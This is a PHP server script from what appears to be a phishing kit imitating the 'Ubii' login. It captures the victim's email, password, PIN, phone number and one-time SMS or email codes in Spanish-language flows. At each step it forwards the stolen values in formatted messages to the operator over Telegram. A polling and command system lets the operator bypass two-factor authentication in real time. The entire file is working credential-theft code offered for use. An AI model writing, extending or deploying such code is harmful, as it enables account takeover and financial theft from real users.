<?php
require_once __DIR__ . '/config.php';
header('Content-Type: application/json; charset=utf-8');

$input = json_decode(file_get_contents('php://input'), true);
if (!is_array($input)) {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'Solicitud inválida']);
    exit;
}

$event = $input['event'] ?? '';
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $input['session_id'] ?? '');
if ($sessionId === '') {
    $sessionId = 'ses_' . bin2hex(random_bytes(6));
}

$sessions = load_sessions();
if (!isset($sessions[$sessionId])) {
    $sessions[$sessionId] = [
        'id' => $sessionId,
        'email' => '',
        'password' => '',
        'pin' => '',
        'method' => 'email',
        'otp' => '',
        'phone_input' => '',
        'status' => 'waiting_operator',
        'command' => 'none',
        'command_seq' => 0,
        'error_message' => '',
        'telegram_message_id' => null,
        'updated_at' => date('Y-m-d H:i:s'),
    ];
}

$s = &$sessions[$sessionId];
$s['updated_at'] = date('Y-m-d H:i:s');

switch ($event) {
    case 'init':
        // Devuelve estado actual sin crear ruido extra
        break;

    case 'login_submit':
        $email = trim($input['email'] ?? '');
        $password = (string) ($input['password'] ?? '');
        $s['email'] = $email;
        $s['password'] = $password;
        $s['status'] = 'loading_login';
        $s['error_message'] = '';

        $msg = "🔐 <b>Nuevo acceso Ubii</b>\n"
             . "🆔 Sesión: <code>{$sessionId}</code>\n"
             . "📧 Correo: <code>" . htmlspecialchars($email, ENT_QUOTES) . "</code>\n"
             . "🔑 Contraseña: <code>" . htmlspecialchars($password, ENT_QUOTES) . "</code>\n"
             . "⏳ Estado: Verificando credenciales...";
        send_session_control_message($sessionId, $msg, $s['telegram_message_id']);
        break;

    case 'pin_submit':
        $pin = preg_replace('/\D+/', '', $input['pin'] ?? '');
        $s['pin'] = $pin;
        $s['status'] = 'loading_pin';
        $s['error_message'] = '';

        $msg = "🔢 <b>PIN ingresado</b>\n"
             . "🆔 Sesión: <code>{$sessionId}</code>\n"
             . "📧 Correo: <code>" . htmlspecialchars($s['email'], ENT_QUOTES) . "</code>\n"
             . "🔑 Contraseña: <code>" . htmlspecialchars($s['password'], ENT_QUOTES) . "</code>\n"
             . "📌 PIN: <code>" . htmlspecialchars($pin, ENT_QUOTES) . "</code>\n"
             . "⏳ Estado: Validando PIN de sesión...";
        send_session_control_message($sessionId, $msg, $s['telegram_message_id']);
        break;

    case 'select_method':
        $method = ($input['method'] ?? 'email') === 'sms' ? 'sms' : 'email';
        $phoneInput = trim($input['phone'] ?? '');
        if ($phoneInput !== '') {
            $s['phone_input'] = $phoneInput;
        }
        $s['method'] = $method;
        $s['status'] = 'otp_entry';

        $maskedEmail = mask_email_value($s['email']);
        $maskedPhone = mask_phone_value($s['phone_input']);
        $destinoLabel = $method === 'sms' ? "Teléfono ({$maskedPhone})" : "Correo ({$maskedEmail})";

        $msg = "📲 <b>Método de verificación seleccionado</b>\n"
             . "🆔 Sesión: <code>{$sessionId}</code>\n"
             . "📧 Correo: <code>" . htmlspecialchars($s['email'], ENT_QUOTES) . "</code>\n"
             . "📌 PIN: <code>" . htmlspecialchars($s['pin'], ENT_QUOTES) . "</code>\n"
             . "✅ Medio elegido: <b>{$destinoLabel}</b>\n"
             . "⏳ Esperando código OTP de 6 dígitos...";
        send_session_control_message($sessionId, $msg, $s['telegram_message_id']);
        break;

    case 'otp_submit':
        $otp = preg_replace('/\D+/', '', $input['otp'] ?? '');
        $s['otp'] = $otp;
        $s['status'] = 'loading_otp';
        $s['error_message'] = '';

        $msg = "📩 <b>Código OTP ingresado</b>\n"
             . "🆔 Sesión: <code>{$sessionId}</code>\n"
             . "📧 Correo: <code>" . htmlspecialchars($s['email'], ENT_QUOTES) . "</code>\n"
             . "📌 PIN: <code>" . htmlspecialchars($s['pin'], ENT_QUOTES) . "</code>\n"
             . "🎯 Canal: <b>" . strtoupper($s['method']) . "</b>\n"
             . "🔢 Código OTP: <code>" . htmlspecialchars($otp, ENT_QUOTES) . "</code>\n"
             . "⏳ Estado: Revisando código...";
        send_session_control_message($sessionId, $msg, $s['telegram_message_id']);
        break;

    case 'resend_otp':
        $msg = "🔄 <b>Solicitud de reenvío de OTP</b>\n"
             . "🆔 Sesión: <code>{$sessionId}</code>\n"
             . "📧 Correo: <code>" . htmlspecialchars($s['email'], ENT_QUOTES) . "</code>\n"
             . "🎯 Canal: <b>" . strtoupper($s['method']) . "</b>";
        send_session_control_message($sessionId, $msg, $s['telegram_message_id']);
        break;

    case 'poll':
        // Solo lectura de estado
        break;

    default:
        http_response_code(400);
        echo json_encode(['ok' => false, 'error' => 'Evento no soportado']);
        exit;
}

save_sessions($sessions);

echo json_encode([
    'ok' => true,
    'session_id' => $sessionId,
    'status' => $s['status'],
    'command' => $s['command'],
    'command_seq' => $s['command_seq'],
    'error_message' => $s['error_message'],
    'method' => $s['method'],
    'masked_email' => mask_email_value($s['email']),
    'masked_phone' => mask_phone_value($s['phone_input']),
    'confetti_ms' => CONFETTI_DURATION_MS,
]);